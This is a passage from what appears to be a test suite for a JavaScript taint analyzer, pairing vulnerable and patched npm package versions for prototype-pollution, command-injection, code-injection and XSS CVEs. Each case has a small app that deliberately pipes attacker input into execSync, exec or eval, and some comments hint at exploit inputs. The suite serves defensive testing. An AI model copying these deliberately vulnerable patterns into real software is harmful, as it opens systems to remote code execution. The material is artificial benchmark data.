    bundle: 'cve-ab/tough-cookie-4.1.3-memstore.js',
    pkgFiles: {
      'store.js': 'cve-ab/tough-cookie-4.1.3-store.js',
      'permuteDomain.js': 'cve-ab/tough-cookie-4.1.3-permuteDomain.js',
      'pathMatch.js': 'cve-ab/tough-cookie-4.1.3-pathMatch.js',
      'utilHelper.js': 'cve-ab/tough-cookie-4.1.3-utilHelper.js',
      'pubsuffix-psl.js': 'cve-ab/tough-cookie-4.1.3-pubsuffix-psl.js',
    },
    deps: {
      universalify: 'cve-ab/universalify-0.2.0.js',
      psl: 'cve-ab/psl-1.9.0.min.js',
    },
    appJs: 'const { MemoryCookieStore } = require("tough-cookie"); const cp = require("node:child_process"); const store = new MemoryCookieStore(); store.putCookie({ domain: process.argv[2], path: process.argv[3], key: process.argv[4], value: process.argv[5] }, () => {}); const probe = {}; if (probe["/polluted"] && probe["/polluted"].cmd) cp.execSync(probe["/polluted"].cmd.value);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 25000 },
    verify: (trace) => {
      const putHit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'putCookie');
      const createHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/tough-cookie/index.js' && c.callee && c.callee.methodName === 'create');
      const cbHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/tough-cookie/index.js' && c.callee && c.callee.calleeName === 'cb');
      return (putHit && createHit && cbHit) ? null : 'app.js did not invoke tough-cookie 4.1.3 Object.create(null) + putCookie -> cb (vacuous)';
    },
  },
  // 39. Node CJS json-pointer 0.6.0 vs 0.6.1 — CVE-2021-23820 (RFC 6901 JSON Pointer prototype pollution)
  {
    id: 'cve-node-json-pointer-0.6.0-vuln',
    mode: 'node-cjs',
    pkgName: 'json-pointer',
    bundle: 'cve-ab/json-pointer-0.6.0.js',
    deps: { foreach: 'cve-ab/foreach-2.0.5.js' },
    appJs: 'const ptr = require("json-pointer"); const cp = require("node:child_process"); ptr.set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via json-pointer 0.6.0 set (CVE-2021-23820)';
    },
  },
  {
    id: 'cve-node-json-pointer-0.6.1-patch',
    mode: 'node-cjs',
    pkgName: 'json-pointer',
    bundle: 'cve-ab/json-pointer-0.6.1.js',
    deps: { foreach: 'cve-ab/foreach-2.0.5.js' },
    appJs: 'const ptr = require("json-pointer"); const cp = require("node:child_process"); ptr.set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.methodName === 'set');
      const parseHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/json-pointer/index.js' && c.callee && c.callee.methodName === 'parse');
      return (hit && parseHit) ? null : 'app.js did not invoke json-pointer 0.6.1 set -> parse (vacuous)';
    },
  },
  // 40. Node CJS json8-merge-patch 1.0.1 vs 1.0.3 — CVE-2020-7768 (RFC 7396 JSON Merge Patch prototype pollution)
  {
    id: 'cve-node-json8-merge-patch-1.0.1-vuln',
    mode: 'node-cjs',
    pkgName: 'json8-merge-patch',
    bundle: 'cve-ab/json8-merge-patch-1.0.1-apply.js',
    appJs: 'const apply = require("json8-merge-patch"); const cp = require("node:child_process"); apply({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via json8-merge-patch 1.0.1 apply (CVE-2020-7768)';
    },
  },
  {
    id: 'cve-node-json8-merge-patch-1.0.3-patch',
    mode: 'node-cjs',
    pkgName: 'json8-merge-patch',
    bundle: 'cve-ab/json8-merge-patch-1.0.3-apply.js',
    appJs: 'const apply = require("json8-merge-patch"); const cp = require("node:child_process"); apply({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'apply');
      const keysHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/json8-merge-patch/index.js' && c.callee && c.callee.methodName === 'keys');
      return (hit && keysHit) ? null : 'app.js did not invoke json8-merge-patch 1.0.3 apply -> Object.keys (vacuous)';
    },
  },
  // 41. Node CJS assign-deep 0.4.7 vs 0.4.8 — CVE-2019-10747 (constructor.prototype bypass when only __proto__ was guarded)
  {
    id: 'cve-node-assign-deep-0.4.7-vuln',
    mode: 'node-cjs',
    pkgName: 'assign-deep',
    bundle: 'cve-ab/assign-deep-0.4.7.js',
    deps: {
      'assign-symbols': 'cve-ab/assign-symbols-1.0.0.js',
      'is-primitive': 'cve-ab/is-primitive-3.0.1.js',
      'kind-of': 'cve-ab/kind-of-6.0.3.js',
    },
    appJs: 'const assign = require("assign-deep"); const cp = require("node:child_process"); assign({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via assign-deep 0.4.7 constructor.prototype bypass (CVE-2019-10747)';
    },
  },
  {
    id: 'cve-node-assign-deep-0.4.8-patch',
    mode: 'node-cjs',
    pkgName: 'assign-deep',
    bundle: 'cve-ab/assign-deep-0.4.8.js',
    deps: {
      'assign-symbols': 'cve-ab/assign-symbols-1.0.0.js',
      'is-primitive': 'cve-ab/is-primitive-3.0.1.js',
      'kind-of': 'cve-ab/kind-of-6.0.3.js',
    },
    appJs: 'const assign = require("assign-deep"); const cp = require("node:child_process"); assign({}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'assign');
      const guardHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/assign-deep/index.js' && c.callee && c.callee.calleeName === 'isValidKey');
      return (hit && guardHit) ? null : 'app.js did not invoke assign-deep 0.4.8 assign -> isValidKey (vacuous)';
    },
  },
  // 42. Node CJS nestie 1.0.0 vs 1.0.2 — CVE-2021-25947 (nested key expansion prototype pollution)
  {
    id: 'cve-node-nestie-1.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'nestie',
    bundle: 'cve-ab/nestie-1.0.0.js',
    appJs: 'const { nestie } = require("nestie"); const cp = require("node:child_process"); nestie(JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via nestie 1.0.0 (CVE-2021-25947)';
    },
  },
  {
    id: 'cve-node-nestie-1.0.2-patch',
    mode: 'node-cjs',
    pkgName: 'nestie',
    bundle: 'cve-ab/nestie-1.0.2.js',
    appJs: 'const { nestie } = require("nestie"); const cp = require("node:child_process"); nestie(JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'nestie');
      const splitHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/nestie/index.js' && c.callee && c.callee.methodName === 'split');
      return (hit && splitHit) ? null : 'app.js did not invoke nestie 1.0.2 -> split (vacuous)';
    },
  },
  // 43. Node CJS just-extend 4.0.0 vs 4.1.1 — CVE-2021-25945 (deep extend prototype pollution)
  {
    id: 'cve-node-just-extend-4.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'just-extend',
    bundle: 'cve-ab/just-extend-4.0.0.js',
    appJs: 'const extend = require("just-extend"); const cp = require("node:child_process"); extend(true, {}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via just-extend 4.0.0 (CVE-2021-25945)';
    },
  },
  {
    id: 'cve-node-just-extend-4.1.1-patch',
    mode: 'node-cjs',
    pkgName: 'just-extend',
    bundle: 'cve-ab/just-extend-4.1.1.js',
    appJs: 'const extend = require("just-extend"); const cp = require("node:child_process"); extend(true, {}, JSON.parse(process.argv[2])); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'extend');
      const guardHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/just-extend/index.js' && c.callee && c.callee.calleeName === 'isUnextendable');
      return (hit && guardHit) ? null : 'app.js did not invoke just-extend 4.1.1 -> isUnextendable (vacuous)';
    },
  },
  // 44. Node CJS just-safe-set 2.2.1 vs 2.2.2 — CVE-2021-25943 (path setter prototype pollution)
  {
    id: 'cve-node-just-safe-set-2.2.1-vuln',
    mode: 'node-cjs',
    pkgName: 'just-safe-set',
    bundle: 'cve-ab/just-safe-set-2.2.1.js',
    appJs: 'const set = require("just-safe-set"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via just-safe-set 2.2.1 (CVE-2021-25943)';
    },
  },
  {
    id: 'cve-node-just-safe-set-2.2.2-patch',
    mode: 'node-cjs',
    pkgName: 'just-safe-set',
    bundle: 'cve-ab/just-safe-set-2.2.2.js',
    appJs: 'const set = require("just-safe-set"); const cp = require("node:child_process"); set({}, process.argv[2], process.argv[3]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'set');
      const guardHit = trace.calls.some(c => c.site && c.site.file === 'node_modules/just-safe-set/index.js' && c.callee && c.callee.calleeName === 'prototypeCheck');
      return (hit && guardHit) ? null : 'app.js did not invoke just-safe-set 2.2.2 -> prototypeCheck (vacuous)';
    },
  },
  // 45. Node CJS yargs-parser 18.1.0 vs 18.1.2 — CVE-2020-7608 (CLI dot-path prototype pollution)
  {
    id: 'cve-node-yargs-parser-18.1.0-vuln',
    mode: 'node-cjs',
    pkgName: 'yargs-parser',
    pkgJson: { name: 'yargs-parser', version: '18.1.0', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/yargs-parser-18.1.0.js',
      'lib/tokenize-arg-string.js': 'cve-ab/yargs-parser-18.1.0-tok.js',
    },
    deps: {
      camelcase: 'cve-ab/camelcase-5.3.1.js',
      decamelize: 'cve-ab/decamelize-1.2.0.js',
    },
    appJs: 'const parse = require("yargs-parser"); const cp = require("node:child_process"); parse(["--" + process.argv[2] + "=" + process.argv[3]]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via yargs-parser 18.1.0 (CVE-2020-7608)';
    },
  },
  {
    id: 'cve-node-yargs-parser-18.1.2-patch',
    mode: 'node-cjs',
    pkgName: 'yargs-parser',
    pkgJson: { name: 'yargs-parser', version: '18.1.2', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/yargs-parser-18.1.2.js',
      'lib/tokenize-arg-string.js': 'cve-ab/yargs-parser-18.1.2-tok.js',
    },
    deps: {
      camelcase: 'cve-ab/camelcase-5.3.1.js',
      decamelize: 'cve-ab/decamelize-1.2.0.js',
    },
    appJs: 'const parse = require("yargs-parser"); const cp = require("node:child_process"); parse(["--" + process.argv[2] + "=" + process.argv[3]]); const probe = {}; if (probe.cmd) cp.execSync(probe.cmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 30000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'parse');
      const guardHit = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/yargs-parser/index.js' &&
        c.callee && c.callee.calleeName === 'sanitizeKey'
      );
      return (hit && guardHit) ? null : 'app.js did not invoke yargs-parser 18.1.2 -> sanitizeKey (vacuous)';
    },
  },
  // 46. Node CJS serialize-javascript 3.0.0 vs 3.1.0 — CVE-2020-7660 (escaped placeholder breakout in JS code sink)
  {
    id: 'cve-node-serialize-javascript-3.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'serialize-javascript',
    bundle: 'cve-ab/serialize-javascript-3.0.0.js',
    appJs: 'const serialize = require("serialize-javascript"); const out = serialize({ user: process.argv[2], re: /ok/ }); eval("(" + out + ")");',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected code sink flow via serialize-javascript 3.0.0 (CVE-2020-7660)';
    },
  },
  {
    id: 'cve-node-serialize-javascript-3.1.0-warn',
    classification: 'sound-warning',
    mode: 'node-cjs',
    pkgName: 'serialize-javascript',
    bundle: 'cve-ab/serialize-javascript-3.1.0.js',
    deps: {
      randombytes: 'cve-ab/randombytes-2.1.0.js',
    },
    appJs: 'const serialize = require("serialize-javascript"); const out = serialize({ user: process.argv[2], re: /ok/ }); eval("(" + out + ")");',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected sound-warning code sink flow for serialize-javascript 3.1.0';
    },
  },
  // 47. Node CJS sanitize-url 5.0.2 vs 7.1.1 — CVE-2021-23648 (HTML entity bypass) & unescaped HTML-attribute quote breakout
  {
    id: 'cve-node-sanitize-url-5.0.2-vuln',
    mode: 'node-cjs',
    pkgName: 'sanitize-url',
    bundle: 'cve-ab/sanitize-url-5.0.2.js',
    appJs: 'const http = require("node:http"); const { sanitizeUrl } = require("sanitize-url"); http.createServer((req, res) => { res.end("<a href=\\"" + sanitizeUrl(req.url) + "\\">link</a>"); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected html sink flow via sanitize-url 5.0.2 (CVE-2021-23648)';
    },
  },
  {
    id: 'cve-node-sanitize-url-7.1.1-html-attr-vuln',
    mode: 'node-cjs',
    pkgName: 'sanitize-url',
    pkgJson: { name: 'sanitize-url', version: '7.1.1', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/sanitize-url-7.1.1.js',
      'constants.js': 'cve-ab/sanitize-url-7.1.1-constants.js',
    },
    // Even sanitize-url 7.1.1 returns '/" onclick="alert(1)' verbatim (V8-verified),
    // so interpolating its output directly into raw HTML `<a href="...">` is a genuine XSS.
    appJs: 'const http = require("node:http"); const { sanitizeUrl } = require("sanitize-url"); http.createServer((req, res) => { res.end("<a href=\\"" + sanitizeUrl(req.url) + "\\">link</a>"); });',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'html' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected html sink flow for raw HTML attribute interpolation of sanitize-url 7.1.1';
    },
  },
  {
    id: 'cve-node-sanitize-url-7.1.1-safe-tn',
    mode: 'node-cjs',
    pkgName: 'sanitize-url',
    pkgJson: { name: 'sanitize-url', version: '7.1.1', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/sanitize-url-7.1.1.js',
      'constants.js': 'cve-ab/sanitize-url-7.1.1-constants.js',
    },
    appJs: 'const http = require("node:http"); const { sanitizeUrl } = require("sanitize-url"); http.createServer((req, res) => { res.end("<a href=\\"" + sanitizeUrl("https://example.com/docs") + "\\">link</a>"); });',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'sanitizeUrl');
      return hit ? null : 'app.js did not invoke sanitizeUrl (vacuous)';
    },
  },
  // 48. Node CJS eta 1.14.2 vs 2.0.0 — CVE-2022-25967 (renderFile passes user data as config when 3rd arg is callback, enabling varName/RCE in new Function)
  {
    id: 'cve-node-eta-1.14.2-vuln',
    mode: 'node-cjs',
    pkgName: 'eta',
    bundle: 'cve-ab/eta-1.14.2.js',
    appJs: [
      'const eta = require("eta");',
      'eta.configure({ views: "/srv/views" });',
      'const data = JSON.parse(process.argv[2]);',
      'eta.renderFile("welcome.eta", data, (err, html) => { if (!err) process.stdout.write(html); });',
    ].join('\n'),
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 35000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'node_modules/eta/index.js'
      );
      return hit ? null : 'expected code sink flow inside node_modules/eta/index.js via eta 1.14.2 (CVE-2022-25967)';
    },
  },
  {
    id: 'cve-node-eta-2.0.0-patch',
    mode: 'node-cjs',
    pkgName: 'eta',
    bundle: 'cve-ab/eta-2.0.0.js',
    appJs: [
      'const eta = require("eta");',
      'eta.configure({ views: "/srv/views" });',
      'const data = JSON.parse(process.argv[2]);',
      'eta.renderFile("welcome.eta", data, (err, html) => { if (!err) process.stdout.write(html); });',
    ].join('\n'),
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c =>
        c.callee && c.callee.calleeName === 'compile' && c.site && c.site.file === 'node_modules/eta/index.js'
      );
      return hit ? null : 'eta 2.0.0 renderFile did not reach compile() (vacuous)';
    },
  },
  // 49. Node CJS shell-quote 1.7.2 vs 1.7.3 — CVE-2021-42740 ([A-z] char range includes backtick/backslash, enabling /bin/sh command substitution)
  {
    id: 'cve-node-shell-quote-1.7.2-vuln',
    mode: 'node-cjs',
    pkgName: 'shell-quote',
    bundle: 'cve-ab/shell-quote-1.7.2.js',
    appJs: 'const cp = require("node:child_process"); const { quote } = require("shell-quote"); cp.execSync(quote(["echo", process.argv[2]]));',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow via shell-quote 1.7.2 (CVE-2021-42740)';
    },
  },
  {
    id: 'cve-node-shell-quote-1.7.3-patch',
    mode: 'node-cjs',
    pkgName: 'shell-quote',
    bundle: 'cve-ab/shell-quote-1.7.3.js',
    appJs: 'const cp = require("node:child_process"); const { quote } = require("shell-quote"); cp.execSync(quote(["echo", process.argv[2]]));',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'quote');
      return hit ? null : 'app.js did not invoke shell-quote.quote (vacuous)';
    },
  },
  {
    id: 'cve-node-shell-quote-1.7.3-cmdpos-vuln',
    mode: 'node-cjs',
    pkgName: 'shell-quote',
    bundle: 'cve-ab/shell-quote-1.7.3.js',
    // Attacker controls command name (position 0): quoting cannot prevent executing an arbitrary binary.
    appJs: 'const cp = require("node:child_process"); const { quote } = require("shell-quote"); cp.execSync(quote([process.argv[2]]));',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' && f.sink.location && f.sink.location.file === 'app.js'
      );
      return hit ? null : 'expected command sink flow when attacker controls position-0 command name';
    },
  },
  // 50. Node CJS json-ptr 2.0.0 vs 2.1.0 — CVE-2021-23820 (unescaped single quote in compilePointerDereference new Function body)
  {
    id: 'cve-node-json-ptr-2.0.0-vuln',
    mode: 'node-cjs',
    pkgName: 'json-ptr',
    pkgJson: { name: 'json-ptr', version: '2.0.0', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/json-ptr-2.0.0.js',
      'pointer.js': 'cve-ab/json-ptr-2.0.0-pointer.js',
      'types.js': 'cve-ab/json-ptr-2.0.0-types.js',
      'util.js': 'cve-ab/json-ptr-2.0.0-util.js',
    },
    deps: { tslib: 'cve-ab/tslib-1.14.1.js' },
    appJs: 'const { JsonPointer } = require("json-ptr"); const data = { a: 1 }; JsonPointer.get(data, process.argv[2]);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'code' && f.sink.location && f.sink.location.file === 'node_modules/json-ptr/util.js'
      );
      return hit ? null : 'expected code sink flow in json-ptr 2.0.0 util.js (CVE-2021-23820)';
    },
  },
  {
    id: 'cve-node-json-ptr-2.1.0-patch',
    mode: 'node-cjs',
    pkgName: 'json-ptr',
    pkgJson: { name: 'json-ptr', version: '2.1.0', main: 'index.js' },
    pkgFiles: {
      'index.js': 'cve-ab/json-ptr-2.1.0.js',
      'pointer.js': 'cve-ab/json-ptr-2.1.0-pointer.js',
      'types.js': 'cve-ab/json-ptr-2.1.0-types.js',
      'util.js': 'cve-ab/json-ptr-2.1.0-util.js',
    },
    deps: { tslib: 'cve-ab/tslib-1.14.1.js' },
    appJs: 'const { JsonPointer } = require("json-ptr"); const data = { a: 1 }; JsonPointer.get(data, process.argv[2]);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/json-ptr/util.js' &&
        c.callee && c.callee.calleeName === 'Function'
      );
      return hit ? null : 'json-ptr 2.1.0 did not reach new Function in compilePointerDereference (vacuous)';
    },
  },
  // 51. Node CJS merge-deep 3.0.2 vs 3.0.3 — CVE-2020-28281 (constructor.prototype pollution via deep merge across 7 transitive CJS packages)
  {
    id: 'cve-node-merge-deep-3.0.2-vuln',
    mode: 'node-cjs',
    pkgName: 'merge-deep',
    pkgJson: { name: 'merge-deep', version: '3.0.2', main: 'index.js' },
    bundle: 'cve-ab/merge-deep-3.0.2.js',
    deps: {
      'arr-union': 'cve-ab/arr-union-3.1.0.js',
      'clone-deep': 'cve-ab/clone-deep-4.0.1.js',
      'shallow-clone': 'cve-ab/shallow-clone-3.0.1.js',
      'kind-of': 'cve-ab/kind-of-6.0.3.js',
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const cp = require("child_process"); const merge = require("merge-deep"); try { merge({}, JSON.parse(process.argv[2])); } catch (e) {} const cfg = {}; if (cfg.shellCmd) cp.exec(cfg.shellCmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' &&
        f.sink.location && f.sink.location.file === 'app.js' &&
        Array.isArray(f.via) && f.via.some(v => v.kind === 'prototype-pollution' && v.target === 'Object.prototype')
      );
      return hit ? null : 'expected command sink flow via Object.prototype pollution in merge-deep 3.0.2 (CVE-2020-28281)';
    },
  },
  {
    id: 'cve-node-merge-deep-3.0.3-patch',
    mode: 'node-cjs',
    pkgName: 'merge-deep',
    pkgJson: { name: 'merge-deep', version: '3.0.3', main: 'index.js' },
    bundle: 'cve-ab/merge-deep-3.0.3.js',
    deps: {
      'arr-union': 'cve-ab/arr-union-3.1.0.js',
      'clone-deep': 'cve-ab/clone-deep-4.0.1.js',
      'shallow-clone': 'cve-ab/shallow-clone-3.0.1.js',
      'kind-of': 'cve-ab/kind-of-6.0.3.js',
      'is-plain-object': 'cve-ab/is-plain-object-2.0.4.js',
      'isobject': 'cve-ab/isobject-3.0.1.js',
    },
    appJs: 'const cp = require("child_process"); const merge = require("merge-deep"); try { merge({}, JSON.parse(process.argv[2])); } catch (e) {} const cfg = {}; if (cfg.shellCmd) cp.exec(cfg.shellCmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 20000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'merge');
      const guarded = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/merge-deep/index.js' &&
        c.callee && c.callee.calleeName === 'isValidKey'
      );
      return (hit && guarded) ? null : 'app.js did not invoke merge-deep 3.0.3 with isValidKey guard (vacuous)';
    },
  },
  // 52. Node CJS undefsafe 2.0.2 vs 2.0.3 — CVE-2019-10795 (prototype pollution via dot-path write)
  {
    id: 'cve-node-undefsafe-2.0.2-vuln',
    mode: 'node-cjs',
    pkgName: 'undefsafe',
    pkgJson: { name: 'undefsafe', version: '2.0.2', main: 'index.js' },
    bundle: 'cve-ab/undefsafe-2.0.2.js',
    appJs: 'const cp = require("node:child_process"); const undefsafe = require("undefsafe"); undefsafe({}, process.argv[2], process.argv[3]); const cfg = {}; if (cfg.shellCmd) cp.execSync(cfg.shellCmd);',
    expectedMinFlows: 1,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.taintFlows.some(f =>
        f.sink && f.sink.kind === 'command' &&
        f.sink.location && f.sink.location.file === 'app.js' &&
        Array.isArray(f.via) && f.via.some(v => v.kind === 'prototype-pollution' && v.target === 'Object.prototype')
      );
      return hit ? null : 'expected command sink flow via Object.prototype pollution in undefsafe 2.0.2 (CVE-2019-10795)';
    },
  },
  {
    id: 'cve-node-undefsafe-2.0.3-patch',
    mode: 'node-cjs',
    pkgName: 'undefsafe',
    pkgJson: { name: 'undefsafe', version: '2.0.3', main: 'index.js' },
    bundle: 'cve-ab/undefsafe-2.0.3.js',
    appJs: 'const cp = require("node:child_process"); const undefsafe = require("undefsafe"); undefsafe({}, process.argv[2], process.argv[3]); const cfg = {}; if (cfg.shellCmd) cp.execSync(cfg.shellCmd);',
    expectedMaxFlows: 0,
    allowPartial: false,
    options: { z3: false },
    budget: { timeoutMs: 15000 },
    verify: (trace) => {
      const hit = trace.calls.some(c => c.site && c.site.file === 'app.js' && c.callee && c.callee.calleeName === 'undefsafe');
      const guarded = trace.calls.some(c =>
        c.site && c.site.file === 'node_modules/undefsafe/index.js' &&
        c.callee && c.callee.methodName === 'getOwnPropertyNames'
      );
      return (hit && guarded) ? null : 'app.js did not invoke undefsafe 2.0.3 own-property guard (vacuous)';
    },
  },
  // 53. Node CJS ejs 3.1.9 vs 3.1.10 — CVE-2024-33883 (prototype pollution gadget into Template options -> new Function RCE)
  {
    id: 'cve-node-ejs-3.1.9-proto-vuln',
    mode: 'node-cjs',
    pkgName: 'ejs',
    pkgJson: { name: 'ejs', version: '3.1.9', main: './lib/ejs.js' },
    pkgFiles: {
      'lib/ejs.js': 'cve-ab/ejs-3.1.9.js',
      'lib/utils.js': 'cve-ab/ejs-3.1.9-utils.js',
    },
